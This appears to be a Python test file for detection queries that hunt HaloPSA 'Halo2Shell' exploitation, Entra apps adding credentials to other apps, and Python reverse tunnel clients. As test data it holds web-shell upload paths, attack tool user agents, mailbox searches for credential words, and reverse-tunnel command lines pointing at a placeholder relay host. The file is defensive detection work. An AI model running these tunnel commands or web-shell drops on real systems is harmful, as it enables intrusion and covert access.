def _halo_chain(times=(0, 2, 120, 240), **kw):
    paths = ("/api/Tickets", "/api/Tickets", "/api/EmailStore", "/api/EmailTemplate/preview")
    return [_halo("POST", p, t, **dict(dict(status=201), **kw)) for p, t in zip(paths, times)]


def _halo_one(events):  # the single finding label, or "" when nothing is reported
    got = [label for _, _, label in halo_spl(events)]
    assert len(got) <= 1, got
    return got[0] if got else ""


def test_halo2shell_sentitems_paths():
    for path in ("/api/Attachments/SentItems/4711/t-9af3c1.rxt", "/api/attachments/sentitems/4711/P-00ff.RXT", "/Attachments/SentItems/1/w-12ab.js",
                 "/Attachments/%53entItems/1/h-12ab.exe", "/Attachments%2FSentItems%2F1%2Fr-12ab%2Eps1", "/halo/api/Attachments/SentItems/1/web.config",
                 "/Attachments//SentItems/1/x.aspx/info", "/Attachments\\SentItems\\1\\x.ashx", "/Attachments/SentItems/1/x.dll."):
        assert _halo_one([_halo("GET", path, ua=HALO_CHROME)]).startswith("1 Script"), path
        for status in (403, 404, 500):
            assert _halo_one([_halo("GET", path, status=status)]).startswith("3 Script"), (path, status)
    assert "no 2xx answer logged" in _halo_one([_halo("GET", "/Attachments/SentItems/1/t-9af3c1.rxt", sc_status=None)])  # status field not logged
    for path in ("/api/Attachments/SentItems/4711/quote.pdf", "/Attachments/SentItems/1/logo.png", "/Attachments/SentItems/1/notes.exe.txt",
                 "/Attachments/SentItems/1/web.config.pdf", "/Attachments/SentItems/1/out.txt"):
        assert _halo_one([_halo("GET", path, ua=HALO_CHROME)]).startswith("2 Other"), path  # Halo: normal use does not request this path
        assert _halo_one([_halo("GET", path, ua="Halo2Shell/1.0")]).startswith("2 Other"), path
        assert _halo_one([_halo("GET", path, status=404)]).startswith("4 Other"), path
    for path, query in (("/Attachments/Tickets/1/x.ps1", "-"), ("/api/Attachments/4711", "-"), ("/scripts/app.js", "-"), ("/Mail/SentItems/1/a.js", "-"),
                        ("/Attachments/SentItemsArchive/a.js", "-"), ("/portal/login", "returnUrl=/Attachments/SentItems/1/a.ps1")):
        assert not halo_spl([_halo("GET", path, cs_uri_query=query)]), path
    assert _halo_one([_halo("GET", "/Attachments/SentItems/1/a.ps1", ip="-")]).startswith("1 ")  # an unknown client is still reported


def test_halo2shell_user_agents():
    for ua in ("Halo2Shell/1.0", "Halo2Shell-probe/1.0", "halo2shell/2.0", "Mozilla/5.0+(halo-fp)", "curl/7.88.1,+Mozilla/5.0+(halo-fp)", "Mozilla/5.0 (halo-fp)"):
        assert _halo_one([_halo("POST", "/api/Tickets", ua=ua, status=201)]).startswith("1 Halo2Shell"), ua
        assert _halo_one([_halo("POST", "/api/Tickets", ua=ua, status=403)]).startswith("3 Halo2Shell"), ua
        assert _halo_one([_halo("GET", "/api/InstanceInfo", ua=ua)]).startswith("3 Halo2Shell"), ua
    for field in ("http_user_agent", "cs_User_Agent_"):  # CIM name, and the name some extractions give cs(User-Agent)
        assert _halo_one([_halo("GET", "/", ua="-", **{field: "Halo2Shell/1.0"})]).startswith("3 Halo2Shell"), field
    for ua in ("python-requests/2.28.1", "curl/8.7.1", "halo-fpx/1", "HaloPSA/3.1", "-", "Mozilla/5.0"):
        assert not halo_spl([_halo("POST", "/api/Tickets", ua=ua, status=201)]), ua


def test_halo2shell_sequence():
    chain = "1 Ticket posts"
    for ev in (_halo_chain(), _halo_chain((3500, 3510, 3590, 3700)),  # crosses a clock hour
               _halo_chain((5, 5, 5, 5))[::-1],  # IIS logs whole seconds, rows can arrive in any order
               _halo_chain(ua="-"), _halo_chain(ua="Mozilla/5.0"), _halo_chain(status=200),
               _halo_chain(ua="Mozilla/5.0+(Windows+NT;+Windows+NT+10.0;+en-US)+WindowsPowerShell/5.1.20348.1"),
               [dict(e, cs_User_Agent=u) for e, u in zip(_halo_chain(), ("curl/8.7.1", "python-requests/2.28.1", "Go-http-client/1.1", "curl/8.7.1"))],
               [dict(e, cs_uri_stem="/halo" + e["cs_uri_stem"].lower() + "/") for e in _halo_chain()],
               [dict(host="halo01", t=e["t"], src_ip=e["c_ip"], http_method="post", uri_path=e["cs_uri_stem"], status="201",
                     http_user_agent="curl/8.7.1") for e in _halo_chain()],
               _halo_chain() + [_halo("POST", "/api/Tickets", 200, ip="203.0.113.7", ua=HALO_CHROME)]):
        assert _halo_one(ev).startswith(chain), ev
    assert _halo_one([e for e in _halo_chain() if "EmailStore" not in e["cs_uri_stem"]]).startswith("2 ")  # Huntress: tickets, then preview
    refused = [dict(e, sc_status="500") if "EmailStore" in e["cs_uri_stem"] else e for e in _halo_chain()]
    assert _halo_one(refused).startswith("2 ")
    # a real browser user agent on the sequence is an agent at work, also in a phone app or an old Outlook add-in; the tool agent wins over the browser rule
    for ua in (HALO_CHROME, "Mozilla/5.0+(X11;+Linux+x86_64;+rv:146.0)+Gecko/20100101+Firefox/146.0",
               "Mozilla/5.0+(iPhone;+CPU+iPhone+OS+18_1+like+Mac+OS+X)+AppleWebKit/605.1.15+(KHTML,+like+Gecko)+Mobile/15E148",
               "Mozilla/5.0+(Windows+NT+10.0;+WOW64;+Trident/7.0;+rv:11.0)+like+Gecko"):
        assert not halo_spl(_halo_chain(ua=ua)), ua
    assert {x[2][:14] for x in halo_spl(_halo_chain(ua="Halo2Shell/1.0"))} == {"1 Ticket posts", "1 Halo2Shell t"}


def test_halo2shell_sequence_benign():
    c = _halo_chain()
    for ev in ([_halo("POST", "/api/Tickets", t, status=201) for t in range(0, 600, 5)],  # an integration that only posts tickets
               [_halo("POST", "/api/Tickets", t, status=201) for t in range(0, 60, 5)] + [_halo("POST", "/api/EmailStore", 70, status=201)],
               [_halo("GET", e["cs_uri_stem"], e["t"]) for e in c],
               c[1:],  # one ticket is not several
               _halo_chain((200, 202, 100, 0)),  # wrong order
               _halo_chain((0, 1801, 3700, 3800)), _halo_chain((0, 2, 10, 5000)), _halo_chain((0, 2, 5000, 5010)),  # too far apart
               _halo_chain(status=401), _halo_chain(status=500), c[:3] + [dict(c[3], sc_status="403")],
               c[:2] + [dict(e, c_ip="203.0.113.7") for e in c[2:]], c[:2] + [dict(e, host="halo02") for e in c[2:]],
               _halo_chain(ip=None), _halo_chain(ip="-"), _halo_chain(ip=""),  # unknown clients are not one client
               c[:2] + [_halo("POST", "/api/EmailStore/5", 10), _halo("POST", "/api/EmailTemplate", 20), _halo("POST", "/api/EmailTemplate/preview/x", 30)],
               [_halo("POST", "/api/Tickets/123", 0), _halo("POST", "/api/Tickets/124", 1), *c[2:]],
               c[2:], c[3:]):
        assert not halo_spl(ev), (ev, halo_spl(ev))


# ---------- T1098.001 / T1078.004 application adds a credential to another application (KQL) ----------
APPCRED_KQL = "kql/persistence/app-adds-credential-to-other-app.kql"
APPCRED_CERTS = "Update application \u2013 Certificates and secrets management"
APPCRED_SP = "Add service principal credentials"
AC_A, AC_ASP = "aaaaaaaa-0000-4000-8000-000000000001", "aaaaaaaa-0000-4000-8000-000000000002"  # acting app: app ID, service principal object ID
AC_B, AC_BSP, AC_BOBJ = ("bbbbbbbb-0000-4000-8000-00000000000%d" % i for i in (1, 2, 3))  # target: app ID, service principal and application object IDs
AC_OLD, AC_NEW = "cccccccc-0000-4000-8000-000000000001", "dddddddd-0000-4000-8000-000000000001"  # key IDs


def appcred_kql(audits, signins=(), graph=(), kql=None):
    """Emulate the hunt on raw AuditLogs-shaped rows; days are floats in "t". Returns [(severity, signal)] in output order."""
    import json
    from urllib.parse import unquote
    kql = kql or _read(APPCRED_KQL)
    assert kql, "app credential KQL hunt missing"
    rx = dict(re.findall(r'let (\w+Rx) = @"(.*)";', kql))
    allowed, names = _kql_list(kql, "AllowedChanges"), _kql_list(kql, "Severities")
    window = int(re.search(r"let RaiseWindow = (\d+)d;", kql).group(1))
    _pin(kql, '| where OperationName =~ "Add service principal credentials" or (OperationName startswith "Update application" and OperationName contains "Certificates and secrets management")',
         "| where isempty(tostring(InitiatedBy.user.userPrincipalName))\n",
         "| mv-expand T = TargetResources\n", '| where tostring(T.type) in~ ("Application", "ServicePrincipal")\n',
         'mv-apply P = iff(tostring(T.modifiedProperties) has "displayName", T.modifiedProperties, dynamic([{"displayName": "none"}])) on (',
         'summarize Props = make_bag(bag_pack(tostring(P.displayName), tostring(P.newValue))), OldKeys = take_anyif(tostring(P.oldValue), tostring(P.displayName) == "KeyDescription"))',
         "ActorSp = tolower(tostring(InitiatedBy.app.servicePrincipalId)),",
         'EventActorApp = tolower(coalesce(tostring(InitiatedBy.app.appId), extract(GuidRx, 1, tostring(Props["ActorId.ServicePrincipalNames"])))),',
         "TargetId = tolower(tostring(T.id)),",
         'TargetApp = tolower(coalesce(extract(GuidRx, 1, tostring(Props["TargetId.ServicePrincipalNames"])), extract(AppIdRx, 1, tostring(AdditionalDetails)))),',
         'NewKeys = set_difference(coalesce(extract_all(KeyRx, tolower(tostring(Props.KeyDescription))), dynamic([])), coalesce(extract_all(KeyRx, tolower(OldKeys)), dynamic([]))),',
         'KeyLogged = bag_has_key(Props, "KeyDescription"),', 'Failed = Result !~ "success"\n',
         "| where isnotempty(ActorSp) or isnotempty(EventActorApp)\n", "| where Failed or not(KeyLogged) or array_length(NewKeys) > 0",
         "| join kind=leftouter AppIds on ActorSp\n", "| extend ActorApp = coalesce(EventActorApp, MappedApp)\n",
         '| extend BothSps = TargetType =~ "ServicePrincipal" and isnotempty(ActorSp) and isnotempty(TargetId)\n',
         "| where not(iff(BothSps, ActorSp == TargetId, isnotempty(ActorApp) and ActorApp == TargetApp))\n",
         '| where not(ActorApp in~ (AllowedChanges) or ActorSp in~ (AllowedChanges) or strcat(ActorApp, " > ", TargetApp) in~ (AllowedChanges))',
         'OtherApp = BothSps or (isnotempty(ActorApp) and isnotempty(TargetApp))',
         "ActorKey = coalesce(ActorApp, ActorSp), TargetKey = coalesce(TargetApp, TargetId)",
         '| where ResultType in ("0", "Success")', "KeyId = tolower(ServicePrincipalCredentialKeyId)",
         '| where RequestMethod =~ "GET" and ResponseStatusCode between (200 .. 299) and isempty(UserId)',
         "Search = url_decode(extract(SearchRx, 1, RequestUri))\n    | where Search matches regex WordRx",
         "ActorOldIPs = make_set_if(Value, IsActorIp and First < Added - RaiseWindow)", "ActorNewIPs = make_set_if(Value, IsActorIp and First between ((Added - RaiseWindow) .. (Added + RaiseWindow)))",
         "TargetOldIPs = make_set_if(Value, IsTargetIp and First < Added - RaiseWindow)", "TargetNewIPs = make_set_if(Value, IsTargetIp and First between ((Added - RaiseWindow) .. (Added + RaiseWindow)))",
         'KeyUsedFrom = make_set_if(Value, What == "key")',
         'MailSearches = make_set_if(Value, What == "mail" and First <= Added + RaiseWindow and Last >= Added - RaiseWindow, 10)',
         "ActorNewIPs = iff(array_length(ActorOldIPs) > 0, ActorNewIPs, dynamic([]))", "TargetNewIPs = iff(array_length(TargetOldIPs) > 0, TargetNewIPs, dynamic([]))",
         "KeyUsed = array_length(KeyUsedFrom) > 0",
         "KeyNewIP = array_length(TargetOldIPs) > 0 and array_length(set_difference(KeyUsedFrom, TargetOldIPs, dynamic([\"no address logged\"]))) > 0",
         'Why = case(\n    array_length(ActorNewIPs) > 0, ", Acting App on New Address",\n    array_length(TargetNewIPs) > 0, ", Target App on New Address",'
         '\n    array_length(MailSearches) > 0, ", Mailbox Searched for Credential Words",\n    "")\n| extend Raised = isnotempty(Why)\n',
         'Who = iff(OtherApp, "Another App", "an App, Maybe Its Own")',
         'Failed, strcat("Credential Change Failed on ", Who, Why),', 'not(KeyLogged), strcat("Credentials Changed on ", Who, ", Added Key Not Logged", Why),',
         'KeyNewIP, strcat("Credential Added to ", Who, ", Key Used from New Address"),', 'KeyUsed, strcat("Credential Added to ", Who, ", Key Used"),',
         'strcat("Credential Added to ", Who, Why))',
         "Rank = case(Failed, iff(Raised, 2, 1), not(OtherApp), 2, KeyNewIP, 4, KeyUsed or Raised, 3, 2)", "| sort by Rank desc, Added desc",
         "let AppIds = SignIns\n| where isnotempty(SpId) and isnotempty(AppId)\n| summarize MappedApp = take_any(AppId) by ActorSp = SpId;",
         '(SignIns | where isnotempty(IP) | project TimeGenerated, What = "ip", Value = IP, Ids = pack_array(AppId, SpId))',
         '(SignIns | project TimeGenerated, What = "key", Value = iff(isempty(IP), "no address logged", IP), Ids = pack_array(KeyId))',
         '(Searches | project TimeGenerated, What = "mail", Value = Search, Ids = pack_array(AppId, SpId))\n| mv-expand EvId = Ids to typeof(string)\n| where isnotempty(EvId)\n',
         '| summarize First = min(TimeGenerated), Last = max(TimeGenerated) by EvId, What, Value, Day = iff(What == "mail", bin(TimeGenerated, 1d), datetime(null));',
         "| mv-expand EvId = array_concat(pack_array(ActorKey, TargetKey), NewKeys) to typeof(string)\n| join kind=leftouter Evidence on EvId\n",
         'IsActorIp = What == "ip" and EvId == ActorKey, IsTargetIp = What == "ip" and EvId == TargetKey\n',
         "by Added, Id, CorrelationId, OperationName, Result, ResultReason, Failed, KeyLogged, OtherApp, ActorName = tostring(InitiatedBy.app.displayName), ActorApp, ActorSp,\n"
         "    TargetName = tostring(T.displayName), TargetType, TargetApp, TargetId, NewKeyIds = tostring(NewKeys)\n")
    # both optional tables sit next to an empty typed table, so a workspace without them still gets the core rows
    assert re.findall(r"union isfuzzy=true\n    \(datatable\([^)]*\)\[\]\),\n    \((\w+)\n", kql) == ["AADServicePrincipalSignInLogs", "MicrosoftGraphActivityLogs"]

    def grab(name, text):
        m = re.search(rx[name], text or "")
        return m[1] if m else ""

    ok = [dict(s, AppId=s["AppId"].lower(), key=s.get("key", "").lower()) for s in signins if s.get("ResultType", "0") in ("0", "Success")]
    mapped = {s["sp"]: s["AppId"] for s in ok if s.get("sp")}
    seen = {}  # (id, what, value, day; mail only) -> times
    for s in ok:
        rows = [(i, "ip", s["ip"]) for i in (s["AppId"], s.get("sp")) if i and s.get("ip")]
        rows += [(s["key"], "key", s.get("ip") or "no address logged")] if s["key"] else []
        for r in rows:
            seen.setdefault((*r, None), []).append(s["t"])
    for g in graph:
        search = unquote(grab("SearchRx", g["uri"]))
        if g.get("method", "GET") == "GET" and 200 <= g.get("status", 200) < 300 and not g.get("user") and re.search(rx["WordRx"], search):
            for i in filter(None, (g["AppId"].lower(), g.get("sp"))):
                seen.setdefault((i, "mail", search, int(g["t"])), []).append(g["t"])
    out = []
    for a in audits:
        op, app = a["OperationName"].lower(), a["InitiatedBy"].get("app") or {}
        if not (op == "add service principal credentials" or (op.startswith("update application") and "certificates and secrets management" in op)):
            continue
        if (a["InitiatedBy"].get("user") or {}).get("userPrincipalName"):
            continue
        for tr in a["TargetResources"]:
            if tr["type"].lower() not in ("application", "serviceprincipal"):
                continue
            props = {p["displayName"]: p for p in tr["modifiedProperties"]}
            new = lambda n: (props.get(n) or {}).get("newValue") or ""
            keys = props.get("KeyDescription") or {}
            asp, tid = (app.get("servicePrincipalId") or "").lower(), tr["id"].lower()
            aapp = (app.get("appId") or grab("GuidRx", new("ActorId.ServicePrincipalNames"))).lower()
            tapp = (grab("GuidRx", new("TargetId.ServicePrincipalNames")) or grab("AppIdRx", json.dumps(a["AdditionalDetails"], separators=(",", ":")))).lower()
            added = set(re.findall(rx["KeyRx"], (keys.get("newValue") or "").lower())) - set(re.findall(rx["KeyRx"], (keys.get("oldValue") or "").lower()))
            failed, logged = a["Result"].lower() != "success", bool(keys)
            if not (asp or aapp) or not (failed or not logged or added):
                continue
            aapp = aapp or mapped.get(asp, "")
            both_sps = bool(tr["type"].lower() == "serviceprincipal" and asp and tid)
            if (asp == tid if both_sps else aapp and aapp == tapp) or {aapp, asp, f"{aapp} > {tapp}"} & set(allowed):
                continue
            other = both_sps or bool(aapp and tapp)
            actor, target, t = aapp or asp, tapp or tid, a["t"]
            old_ips = lambda i: {v for (k, what, v, _), ts in seen.items() if k == i and what == "ip" and min(ts) < t - window}
            new_ips = lambda i: old_ips(i) and {v for (k, what, v, _), ts in seen.items() if k == i and what == "ip" and t - window <= min(ts) <= t + window}
            old, actor_new, target_new = old_ips(target), new_ips(actor), new_ips(target)
            used = {v for (k, what, v, _) in seen if what == "key" and k in added}
            mail = any(what == "mail" and k in (actor, target) and min(ts) <= t + window and max(ts) >= t - window for (k, what, v, _), ts in seen.items())
            key_new = bool(old and used - old - {"no address logged"})
            why = (", Acting App on New Address" if actor_new else ", Target App on New Address" if target_new
                   else ", Mailbox Searched for Credential Words" if mail else "")
            raised = bool(why)
            who = "Another App" if other else "an App, Maybe Its Own"
            signal = (f"Credential Change Failed on {who}{why}" if failed else f"Credentials Changed on {who}, Added Key Not Logged{why}" if not logged
                      else f"Credential Added to {who}" + (", Key Used from New Address" if key_new else ", Key Used" if used else why))
            rank = (2 if raised else 1) if failed else 2 if not other else 4 if key_new else 3 if used or raised else 2
            out.append((rank, t, signal))
    _pin(kql, "| extend Severity = tostring(Severities[Rank])")
    return [(names[r], s) for r, _, s in sorted(out, key=lambda x: (-x[0], -x[1]))]


def _ac_keys(*ids, usage="Verify", name="s"):  # pretty-printed as in a public Microsoft 365 audit sample
    return "[" + ",".join('\r\n  "[KeyIdentifier=%s,KeyType=Password,KeyUsage=%s,DisplayName=%s]"' % (i, usage, name) for i in ids) + "\r\n]"


def _ac(op=APPCRED_CERTS, old=(), new=(AC_NEW,), t=20, result="success", actor=None, target=None, details=AC_B, props=None, user=None, usage="Verify", name="s"):
    """One change by app A on app B; the application object by default, the service principal for APPCRED_SP."""
    if target is None:
        target = ("ServicePrincipal", AC_BSP) if op == APPCRED_SP else ("Application", AC_BOBJ)
    if props is None:
        props = [dict(displayName="KeyDescription", oldValue=_ac_keys(*old), newValue=_ac_keys(*new, usage=usage, name=name)),
                 dict(displayName="Included Updated Properties", oldValue=None, newValue='"KeyDescription"')]
    return dict(OperationName=op, Result=result, t=t, InitiatedBy=dict(user=user, app=actor if actor is not None else dict(appId=AC_A, servicePrincipalId=AC_ASP)),
                TargetResources=[dict(type=target[0], id=target[1], modifiedProperties=props)],
                AdditionalDetails=[dict(key="User-Agent", value="python-requests/2.31.0")] + ([dict(key="AppId", value=details)] if details else []))


def _ac_in(app, t, ip, key=AC_OLD, **kw):
    return dict(dict(AppId=app, sp=AC_ASP if app == AC_A else AC_BSP, t=t, ip=ip, key=key), **kw)


def test_app_credential_kql_core():
    added = [("medium", "Credential Added to Another App")]
    for op in (APPCRED_CERTS, APPCRED_CERTS.replace("\u2013", "-"), APPCRED_SP):  # both optional tables are empty here
        assert appcred_kql([_ac(op)]) == added, op  # the app had no credential before
        assert appcred_kql([_ac(op, old=(AC_OLD,), new=(AC_OLD, AC_NEW))]) == added, op
    sp_only = dict(appId=None, displayName="Vendor", servicePrincipalId=AC_ASP)  # appId is null in a public sample event
    names = [dict(displayName="ActorId.ServicePrincipalNames", oldValue=None, newValue='"https://vendor.example/%s;%s"' % (AC_B, AC_A))]
    keys = _ac()["TargetResources"][0]["modifiedProperties"]
    assert appcred_kql([_ac(actor=sp_only, props=keys + names)]) == added
    assert appcred_kql([_ac(actor=sp_only)], [_ac_in(AC_A, 1, "198.51.100.1")]) == added  # app ID from the sign-in logs
    assert appcred_kql([_ac(APPCRED_SP, actor=sp_only, details=None)]) == added  # two service principal object IDs are enough
    # an application object ID can never equal a service principal ID: without app IDs the target stays unproven
    assert appcred_kql([_ac(actor=sp_only)]) == [("medium", "Credential Added to an App, Maybe Its Own")]
    assert appcred_kql([_ac(props=[])]) == [("medium", "Credentials Changed on Another App, Added Key Not Logged")]
    swapped = _ac(details=None)
    swapped["AdditionalDetails"].append(dict(value=AC_B, key="AppId"))  # Kusto does not keep the order of properties
    assert appcred_kql([swapped]) == added
    decoy = _ac(details=None, props=keys)
    decoy["AdditionalDetails"].append(dict(value=AC_B, key="OtherId"))
    assert appcred_kql([decoy]) == [("medium", "Credential Added to an App, Maybe Its Own")]  # another property's GUID is not the app ID
    # two different service principals prove two apps, even if AppId in the details were the acting app's
    assert appcred_kql([_ac(APPCRED_SP, details=AC_A)]) == added
    # the target's own field is read before the unlabelled AppId
    named = [dict(displayName="TargetId.ServicePrincipalNames", oldValue=None, newValue='"%s"' % AC_B)]
    assert appcred_kql([_ac(details=AC_A, props=keys + named)]) == added
    # a new SAML certificate adds a Sign and a Verify key: it is shown, because the Verify key could sign the app in
    pair = _ac_keys(AC_OLD, usage="Sign")[:-3] + "," + _ac_keys(AC_NEW)[1:]
    assert appcred_kql([_ac(APPCRED_SP, props=[dict(displayName="KeyDescription", oldValue="[]", newValue=pair)])]) == added
    # one event, two targets; IDs in upper case
    two = _ac(APPCRED_SP, target=("ServicePrincipal", AC_BSP.upper()), actor=dict(appId=AC_A.upper(), servicePrincipalId=AC_ASP.upper()), details=None)
    two["TargetResources"].append(dict(two["TargetResources"][0], id=AC_ASP))
    assert appcred_kql([two]) == added  # the second target is the app itself
    for result in ("failure", "timeout"):
        assert appcred_kql([_ac(result=result, props=[])]) == [("low", "Credential Change Failed on Another App")]
    # low sorts below medium
    assert [s for s, _ in appcred_kql([_ac(result="failure", t=21), _ac()])] == ["medium", "low"]


def test_app_credential_kql_raised():
    base = [_ac_in(AC_A, 1, "198.51.100.1"), _ac_in(AC_B, 1, "198.51.100.2")]
    bad = "203.0.113.9"
    added = "Credential Added to Another App"
    assert appcred_kql([_ac()], base) == [("medium", added)]
    assert appcred_kql([_ac()], base + [_ac_in(AC_B, 27, bad, key=AC_NEW.upper())]) == [("critical", added + ", Key Used from New Address")]
    assert appcred_kql([_ac()], base + [_ac_in(AC_B, 21, "198.51.100.2", key=AC_NEW)]) == [("high", added + ", Key Used")]
    assert appcred_kql([_ac()], [_ac_in(AC_B, 21, bad, key=AC_NEW)]) == [("high", added + ", Key Used")]  # no earlier sign-ins: new cannot be judged
    assert appcred_kql([_ac()], base + [_ac_in(AC_B, 21, "", key=AC_NEW)]) == [("high", added + ", Key Used")]
    assert appcred_kql([_ac()], base + [_ac_in(AC_A, 19.9, bad)]) == [("high", added + ", Acting App on New Address")]  # stolen secret used from a new address before the change
    assert appcred_kql([_ac()], base + [_ac_in(AC_B, 21, bad)]) == [("high", added + ", Target App on New Address")]
    assert appcred_kql([_ac(result="failure", props=[])], base + [_ac_in(AC_A, 19.9, bad)]) == [("medium", "Credential Change Failed on Another App, Acting App on New Address")]
    # the thief was on the target before this change: that address is not a known one
    assert appcred_kql([_ac()], base + [_ac_in(AC_B, 19.5, bad), _ac_in(AC_B, 21, bad, key=AC_NEW)]) == [("critical", added + ", Key Used from New Address")]
    assert appcred_kql([_ac()], base + [_ac_in(AC_B, 19.5, bad)]) == [("high", added + ", Target App on New Address")]
    assert appcred_kql([_ac()], base + [_ac_in(AC_A, 20.1, bad)]) == [("high", added + ", Acting App on New Address")]  # rotated address after the change
    assert appcred_kql([_ac()], base + [_ac_in(AC_B, 30, bad, key=AC_NEW, ResultType="Success")]) == [("critical", added + ", Key Used from New Address")]  # used ten days later
    for row in (_ac_in(AC_A, 10, bad), _ac_in(AC_A, 24, bad), _ac_in(AC_B, 24, bad), _ac_in(AC_A, 19.9, bad, ResultType="7000215"),
                _ac_in("eeeeeeee-0000-4000-8000-000000000001", 21, bad, key=AC_OLD, sp="eeeeeeee-0000-4000-8000-000000000002")):
        assert appcred_kql([_ac()], base + [row]) == [("medium", added)], row  # too early, too late, failed, another app and key
    assert appcred_kql([_ac()], [_ac_in(AC_A, 19.9, bad)]) == [("medium", added)]
    url = "https://graph.microsoft.com/v1.0/users/%s/messages?%s"
    for q in ("$search=%22password%22&$select=subject", "%24search=%22api%20key%22", "$top=25&$search=%22connection+string%22", "$search=%22passwd%22",
              "$search=%22subject:VPN%22", "$search=sql", "$search=secret"):
        assert appcred_kql([_ac()], base, [dict(AppId=AC_A, t=21, uri=url % ("a@x.com", q))]) == [("high", added + ", Mailbox Searched for Credential Words")], q
    hit = dict(AppId=AC_A, t=21, uri=url % ("a@x.com", "$search=password"))
    for g in (dict(hit, uri=url % ("sql-password@x.com", "$search=%22holiday%22")), dict(hit, uri=url % ("a@x.com", "$search=secretary")), dict(hit, user="u"),
              dict(hit, status=403), dict(hit, t=30), dict(hit, AppId="other"), dict(hit, uri=url % ("a@x.com", "$filter=contains(subject,'password')"))):
        assert appcred_kql([_ac()], base, [g]) == [("medium", added)], g
    assert appcred_kql([_ac()], base, [dict(hit, t=5), dict(hit, t=30)]) == [("medium", added)]  # same search well before and well after, never near the change
    assert appcred_kql([_ac()], base, [dict(hit, AppId=AC_A.upper())]) == [("high", added + ", Mailbox Searched for Credential Words")]
    assert appcred_kql([_ac(APPCRED_SP, details=None)], (), [dict(hit, AppId=AC_B, sp=AC_BSP)]) == [("high", added + ", Mailbox Searched for Credential Words")]
    assert appcred_kql([], base, [hit]) == []  # mailbox searches alone are not a finding here


def test_app_credential_kql_benign():
    own_sp = _ac(APPCRED_SP, target=("ServicePrincipal", AC_ASP), details=AC_A)
    sp_only = dict(appId=None, servicePrincipalId=AC_ASP)
    cases = [
        [_ac(details=AC_A)], [own_sp],  # an app renewing its own secret, on either object
        [_ac(APPCRED_SP, target=("ServicePrincipal", AC_ASP), details=None, actor=sp_only)],
        [_ac(user=dict(userPrincipalName="admin@x.com"), actor={})],
        [_ac(old=(AC_OLD, AC_NEW), new=(AC_OLD,))], [_ac(old=(AC_OLD,), new=())],  # removal
        [_ac(old=(AC_NEW,), name="renamed")],
        [_ac(usage="Sign")],  # a private signing key alone
        [_ac(old=(AC_OLD,), new=(AC_OLD,))],  # expiry or order changed, same key
        [_ac(user=dict(userPrincipalName="dev@x.com"), actor=dict(appId="1b730954-1685-4b74-9bfd-dac224a7b894"))],  # user in a client tool
        [_ac("Update service principal")], [_ac("Update application - Redirect URIs")], [_ac("Add owner to application")], [_ac("Consent to application")],
        [_ac("Add app role assignment to service principal")], [_ac("Delete application")], [_ac(target=("User", AC_BOBJ))], [_ac(target=("Policy", AC_BOBJ))],
        [_ac("Update application")], [_ac("Remove service principal credentials")], [_ac("Add service principal")],
        [_ac(actor=dict(displayName="Vendor"))],
        [_ac(APPCRED_SP, actor=dict(appId="ef5d5c69-a5df-46bb-acaf-426f161a21a2", servicePrincipalId="4f533c31-48ca-4b0b-9e92-9d784f9a991d"))],
    ]
    for events in cases:
        assert appcred_kql(events) == [], events
    assert appcred_kql([_ac(details=AC_A, actor=sp_only)], [_ac_in(AC_A, 1, "198.51.100.1")]) == []  # own app, proven by the sign-in logs
    kql = _read(APPCRED_KQL)
    tuned = lambda v: kql.replace("let AllowedChanges = dynamic([", 'let AllowedChanges = dynamic(["%s", ' % v)
    for v in (AC_A, AC_ASP, f"{AC_A} > {AC_B}"):
        assert appcred_kql([_ac()], kql=tuned(v)) == [], v
    other = _ac(details="eeeeeeee-0000-4000-8000-000000000001")
    assert appcred_kql([other], kql=tuned(f"{AC_A} > {AC_B}")) == [("medium", "Credential Added to Another App")]  # a pair clears one target only


# ---------- T1572 / T1090 Python reverse tunnel client (CQL) ----------
PYTUN_CQL = "cql/command-and-control/python-reverse-tunnel-client.cql"
PYTUN_ID = "d55f7e6d-c28c-4293-a1bc-be86b529551b"
PYTUN_ARGS = f"--server relay.example.net --port 443 --uuid {PYTUN_ID}"
PYTUN_PUB = "\\Users\\Public\\python\\"
PYTUN_PF = "\\Program Files\\Python314\\"
PYTUN_DEV = "\\Users\\dev\\proj\\.venv\\Scripts\\"


def pytun(image, cmd, src=None, platform="Win"):
    """Run one process start through the real query. Returns (first digit of Severity, Finding) or None."""
    src = src or _read(PYTUN_CQL)
    assert src, "Python tunnel CQL hunt missing"
    lines = [l for l in src.splitlines() if l.strip() and not l.strip().startswith("//")]
    assert lines[0] == "#event_simpleName=ProcessRollup2"
    end = next(i for i, l in enumerate(lines) if l.startswith("| groupBy"))
    groups = [(f, name, rx) for f, rx in re.findall(r"(\w+)=/(.*?)/i(?= \||;)", src) for name in re.findall(r"\(\?<(\w+)>", rx)]
    assert [g[1] for g in groups] == ["Script", "Server"], groups
    ev = {"event_platform": platform, "ComputerName": "ws01", "ImageFileName": WIN + image, "CommandLine": cmd}
    for field, name, rx in groups:
        m = re.search(rx.replace("(?<", "(?P<"), ev[field], re.I)
        if m:
            ev[name] = m[name]
    out = _rogue_sc_segment(lines[1:end], ev)
    return out and (out["Severity"][0], out["Finding"])


PYTUN_HIGH, PYTUN_HIDDEN = ("1", "Python with --server and --uuid, Shared Folder"), ("1", "Windowless Python with --server and --uuid")
PYTUN_RENAMED, PYTUN_MED = ("1", "Python Script with --server and --uuid, Interpreter Not Named Python"), ("2", "Python with --server and --uuid")
PYTUN_LOW = ("3", "Windowless Python from Users Public or ProgramData")
PYTUN_ATTACKS = [
    # published shapes, with a neutral host name
    (PYTUN_PUB + "pythonw.exe", f"pythonw.exe client.py {PYTUN_ARGS} --debug", PYTUN_HIGH),
    (PYTUN_PUB + "pythonw.exe", rf'"C:\Users\Public\python\pythonw.exe" "C:\Users\Public\python\client.py" --cert C:\Users\Public\python\cert.pem {PYTUN_ARGS} -debug', PYTUN_HIGH),
    # argument forms
    *[(PYTUN_PUB + "python.exe", "python.exe x.py " + a, PYTUN_HIGH) for a in (
        f"--uuid {PYTUN_ID} --server relay.example.net", f"--server=relay.example.net --uuid={PYTUN_ID}",
        f"-server relay.example.net -uuid {PYTUN_ID}", f'"--server" "relay.example.net" "--uuid" "{PYTUN_ID}"',
        f'"--server=relay.example.net" "--uuid={PYTUN_ID}"', f'--server="relay.example.net" --uuid="{{{PYTUN_ID}}}"',
        "--SERVER 198.51.100.7:443 --UUID host01")],
    # other names, module and extensionless forms
    *[(PYTUN_PUB + n, f"{n} {s} {PYTUN_ARGS}", PYTUN_HIGH) for n in ("python3.exe", "python3.14.exe", "pythonw3.14t.exe", "pyw.exe", "python_d.exe")
      for s in ("client.py", "-m client", "client.dat")],
    # Python installed elsewhere, script in a shared folder; one with forward slashes
